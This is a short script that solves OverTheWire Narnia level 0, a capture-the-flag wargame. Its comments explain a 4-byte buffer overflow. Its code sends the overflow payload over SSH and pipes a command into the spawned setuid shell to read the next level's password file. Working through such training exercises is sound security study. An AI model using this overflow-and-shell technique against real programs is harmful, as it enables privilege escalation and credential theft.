// OverTheWire Narnia level 0 -> 1, solved fully in Talon.
//
// The bug: `scanf("%24s", &buf)` reads 24 bytes into a 20-byte buffer, so the
// 4 bytes after buf spill into `long val`. The program spawns a setuid shell
// when `val == 0xdeadbeef`. The 4-byte overwrite is p32(0xdeadbeef).
//
// The shell that system("/bin/sh") spawns reads its next command from stdin.
// A plain file redirect fails because scanf's stdio buffering slurps the whole
// file, so the shell sees EOF. Streaming the payload and the command over a
// pipe with a short delay in between keeps them apart in time.
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia0", "narnia0", port)

let payload = "A" * 20 + p32(0xdeadbeef)
write("narnia0_payload.bin", payload)
ssh_upload(s, "narnia0_payload.bin", "/tmp/p")

let out = ssh_exec(s, "cd /narnia && (cat /tmp/p; sleep 1; echo 'cat /etc/narnia_pass/narnia1'; sleep 1) | ./narnia0")
print(out.stdout)
if out.stderr != "" then
    print("stderr: " + out.stderr)
end

ssh_close(s)
